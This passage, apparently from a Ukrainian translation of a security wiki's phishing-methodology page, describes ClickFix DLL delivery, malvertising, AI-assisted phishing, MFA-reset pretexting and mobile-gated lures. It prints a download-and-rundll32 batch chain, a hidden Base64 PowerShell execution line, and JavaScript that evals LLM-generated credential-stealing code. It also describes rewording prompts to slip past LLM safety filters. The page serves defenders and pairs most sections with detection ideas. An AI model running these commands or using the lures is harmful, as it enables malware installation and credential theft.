- Якщо ви реагуєте на один із таких ланцюжків, збережіть **мережеві дані та пам’ять після першого успішного запуску**: під час наступних повторних запусків може з’явитися лише безпечний шлях інсталятора/SFX або запуск не вдасться, бо видача корисного навантаження/ключа була прив’язана до початкового сеансу TDS.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Тактика ClickFix для доставлення DLL (фальшиве оновлення CERT)
* Приманка: клонована рекомендація національного CERT із кнопкою **Оновити** , що показує покрокові інструкції з «виправлення». Жертвам пропонують запустити пакетний файл, який завантажує DLL і виконує її через `rundll32`.<sup>[[12]](#references)</sup>
* Типовий ланцюжок командного файлу, який спостерігали:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` зберігає корисне навантаження в `%TEMP%`, коротка затримка приховує мережеві коливання, а потім `rundll32` викликає експортовану точку входу (`notepad`).
* DLL надсилає маячкові сигнали з ідентифікатором хоста й опитує C2 кожні кілька хвилин. Віддалені команди надходять у вигляді **закодованого в Base64 коду PowerShell** , який виконується приховано й з обходом політик:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Це забезпечує гнучкість C2 (сервер може змінювати завдання без оновлення DLL) і приховує вікна консолі. Шукайте дочірні процеси PowerShell у `rundll32.exe`, де разом використовуються `-WindowStyle Hidden`, `FromBase64String` і `Invoke-Expression`.
* Захисники можуть шукати HTTP(S)-зворотні виклики формату `...page.php?tynor=<COMPUTER>sss<USER>` та інтервали опитування у 5 хвилин після завантаження DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Мальвертайзинг через RTB, що запускається показом реклами

На відміну від спонсорованого результату пошуку, для якого потрібне натискання, RTB-реклама може завантажити сторонній JavaScript під час показу рекламного креативу на вебсайті чи в застосунку. Citizen Lab виявила рекламні теги, що зверталися до окремого сервера прийняття рішень, передаючи рекламні ідентифікатори. Більшість показів отримувала порожню відповідь; вибрані покази могли отримувати JavaScript. Тому безпечна відповідь під час повторного відтворення не доводить, що всі глядачі отримували той самий вміст.<sup>[[14]](#references)</sup>

Це **механізм доставки**, а не експлойт сам по собі: виконання JavaScript у контексті відображення реклами автоматично не встановлює шпигунське ПЗ. Базовий експлойт браузера або ОС не було розкрито, тому сам по собі показ реклами чи запит до сервера прийняття рішень не є доказом зараження. Про прив’язування ідентифікаторів у таргетуванні RTB див. [Моделювання загроз і розділення ідентичностей](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Фішингові операції з використанням ШІ
Тепер зловмисники об’єднують **API великих мовних моделей і клонування голосу** , щоб створювати повністю персоналізовані приманки й вести взаємодію в реальному часі.

| Рівень | Приклад використання зловмисником |
|-------|-----------------------------|
|Автоматизація|Створювати й надсилати понад 100 тис. електронних листів / SMS із рандомізованими формулюваннями та посиланнями для відстеження.|
|Генеративний ШІ|Створювати *унікальні* електронні листи з посиланнями на публічні злиття й поглинання та внутрішні жарти із соцмереж; використовувати дипфейк голосу генерального директора у шахрайській схемі зворотного дзвінка.|
|Агентний ШІ|Автономно реєструвати домени, збирати дані з відкритих джерел і готувати наступні листи, коли жертва натискає посилання, але не надсилає облікові дані.|

**Захист:**  
• Додайте **динамічні банери** , які позначатимуть повідомлення, надіслані ненадійними засобами автоматизації (за аномаліями ARC/DKIM).  
• Запровадьте **контрольні фрази для голосової біометричної перевірки** для телефонних запитів із високим ризиком.  
• Постійно моделюйте приманки, створені ШІ, у програмах підвищення обізнаності — статичні шаблони застаріли.

Див. також — зловживання агентним переглядом вебсторінок для фішингу облікових даних:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Див. також — зловживання ШІ-агентами локальними інструментами CLI та MCP (для інвентаризації секретів і виявлення):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Створення фішингового JavaScript під час виконання за допомогою LLM (генерація коду в браузері)

Зловмисники можуть поширювати HTML, що має нешкідливий вигляд, і **генерувати крадій даних під час виконання** , запитуючи JavaScript у **довіреного API LLM** , а потім виконуючи його в браузері (наприклад, через `eval` або динамічний `<script>`).<sup>[[8]](#references)</sup>

1. **Промпт як обфускація:** кодувати URL-адреси для викрадення даних і рядки Base64 у промпті; змінювати формулювання, щоб обходити фільтри безпеки й зменшувати кількість галюцинацій.
2. **Виклик API на стороні клієнта:** під час завантаження JS звертається до публічної LLM (Gemini/DeepSeek тощо) або проксі CDN; у статичному HTML є лише промпт/виклик API.
3. **Складання й виконання:** об’єднати відповідь і виконати її (поліморфний код під час кожного відвідування):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Фішинг/викрадення даних:** згенерований код персоналізує приманку (наприклад, розбирає токени LogoKit) і надсилає облікові дані на приховану в запиті кінцеву точку.

**Ознаки ухилення**
- Трафік спрямовується до відомих доменів LLM або через проксі надійних CDN; іноді — через WebSockets до внутрішнього сервера.
- Статичного корисного навантаження немає; шкідливий JS з’являється лише після рендерингу.
- Недетерміновані генерації створюють **унікальні** програми викрадення даних для кожного сеансу.

**Ідеї для виявлення**
- Запускайте пісочниці з увімкненим JS; позначайте **виконання `eval` під час роботи та динамічне створення скриптів із відповідей LLM**.
- Шукайте POST-запити з фронтенду до API LLM, за якими одразу йдуть виклики `eval`/`Function` для отриманого тексту.
- Сповіщайте про несанкціоновані домени LLM у клієнтському трафіку та подальші POST-запити з обліковими даними.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Виснаження MFA / бомбардування push-сповіщеннями — варіант із примусовим скиданням
Окрім класичного бомбардування push-сповіщеннями, зловмисники просто **примусово запускають повторну реєстрацію MFA** під час дзвінка до служби підтримки, анулюючи наявний токен користувача. Усі наступні запити на вхід виглядають для жертви легітимними.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Відстежуйте події AzureAD/AWS/Okta, у яких **`deleteMFA` + `addMFA`** відбуваються **протягом кількох хвилин з тієї самої IP-адреси**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Перехоплення буфера обміну / Pastejacking

Зловмисники можуть непомітно скопіювати шкідливі команди до буфера обміну жертви зі зламаної або створеної з розрахунком на помилку в написанні вебсторінки, а потім змусити користувача вставити їх у **Win + R**, **Win + X** або вікно термінала, виконуючи довільний код без завантаження файлів чи вкладень.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Мобільний фішинг і поширення шкідливих програм (Android та iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Перехоплення прив’язування пристрою WhatsApp за допомогою соціальної інженерії з QR-кодом
* Сторінка-приманка (наприклад, фальшивий «канал» міністерства/CERT) показує QR-код WhatsApp Web/Desktop і просить жертву відсканувати його, непомітно додаючи зловмисника як **прив’язаний пристрій**.<sup>[[12]](#references)</sup>
* Зловмисник одразу отримує доступ до перегляду чатів і контактів, доки сеанс не буде завершено. Згодом жертви можуть побачити сповіщення «прив’язано новий пристрій»; захисники можуть шукати неочікувані події прив’язування пристроїв невдовзі після відвідування ненадійних сторінок із QR-кодами.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Фішинг із перевіркою мобільного пристрою для обходу сканерів і пісочниць
Зловмисники дедалі частіше приховують фішингові сценарії за простою перевіркою пристрою, щоб настільні сканери не доходили до кінцевих сторінок. Типовий прийом — невеликий скрипт, який перевіряє наявність DOM із підтримкою сенсорного введення й надсилає результат на серверну кінцеву точку; клієнти не з мобільних пристроїв отримують HTTP 500 (або порожню сторінку), тоді як мобільним користувачам показують повний сценарій.<sup>[[7]](#references)</sup>

Мінімальний фрагмент клієнтського коду (типова логіка):

```html
<script src="/static/detect_device.js"></script>
```

Логіка `detect_device.js` (спрощено):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Часто спостережувана поведінка сервера:
- Встановлює cookie сеансу під час першого завантаження.
- Приймає `POST /detect {"is_mobile":true|false}`.
- Повертає 500 (або заглушку) для наступних запитів GET, коли `is_mobile=false`; показує фішинговий вміст лише за значення `true`.

Евристики пошуку та виявлення:
- Запит urlscan: `filename:"detect_device.js" AND page.status:500`
- Вебтелеметрія: послідовність `GET /static/detect_device.js` → `POST /detect` → HTTP 500 для пристроїв, що не є мобільними; для легітимних сценаріїв на мобільних пристроях повертається 200 із подальшим HTML/JS.
- Блокуйте сторінки або ретельно перевіряйте ті, що показують вміст виключно залежно від `ontouchstart` чи подібних перевірок пристрою.

Поради із захисту:
- Запускайте краулери з параметрами відбитка мобільного пристрою та ввімкненим JS, щоб виявляти прихований вміст.
- Сповіщайте про підозрілі відповіді 500 після `POST /detect` на щойно зареєстрованих доменах.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Перевірка камери з боку сервера у фальшивих співбесідах

Портал фальшивої співбесіди може подати збій камери як причину встановити нібито драйвер. В одному з порталів кнопка «Почати» перевіряла наданий сервером облікового запису статус `driverStatus` **перед** викликом `navigator.mediaDevices.getUserMedia()`. Коли статус дорівнював нулю, запит камери пропускався, протягом шести секунд відображався стан перевірки, а потім з’являлася помилка сумісності. Справжній запит камери надсилався лише для облікових записів, позначених як такі, що встановили драйвер. Відео було необов’язковим, тож збій був приманкою, а не технічною передумовою.<sup>[[15]](#references)</sup>

Помилка спрямовувала кандидатів на сторінку «Рекомендована конфігурація VS Code». На цій сторінці за рядком user agent браузера вибирався файл для завантаження, призначений для певної платформи, а кандидату пропонувалося запустити його локально; завантажений інсталятор отримував і запускав завантажувач Node. Саме відкриття сторінки камери не запускало його. У тому самому процесі найму також пропонували тестове завдання додому з окремим [тригером плагіна Tailwind під час збирання](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Створення варіантів доменів, які використовують у фішингу (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Виявлення фішингу: інструменти та методи (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Крадіжка облікових даних і обхід 2FA за допомогою noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Викрадення сеансів і обхід 2FA за допомогою EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Як установити й налаштувати DKIM із Postfix на Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Глобальний звіт Unit 42 про реагування на інциденти за 2025 рік — випуск про соціальну інженерію](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Тихий смішинг — мобільна фішингова інфраструктура та евристики (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Наступний рубіж атак зі збиранням коду під час виконання: використання LLM для генерування фішингового JavaScript у реальному часі](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Видавання себе за інших, перехоплення кліків і TDS: всередині екосистеми розповсюдження шкідливого ПЗ](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Бітсквотинг Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Перехоплення трафіку до windows.com від Microsoft за допомогою зміни бітів (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Кохання? Насправді — підроблений застосунок для знайомств використали як приманку в цільовій кампанії шпигунського ПЗ у Пакистані](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [Індикатори компрометації та зразки ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Викриття AdFection: як Discover-Tech перетворила таргетовану рекламу на канал для шпигунського ПЗ найманців без взаємодії з боку жертви](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Дослідження безпеки JFrog — Contagious Interview — один крок до зараження](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research — Не все те золото, що блищить](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
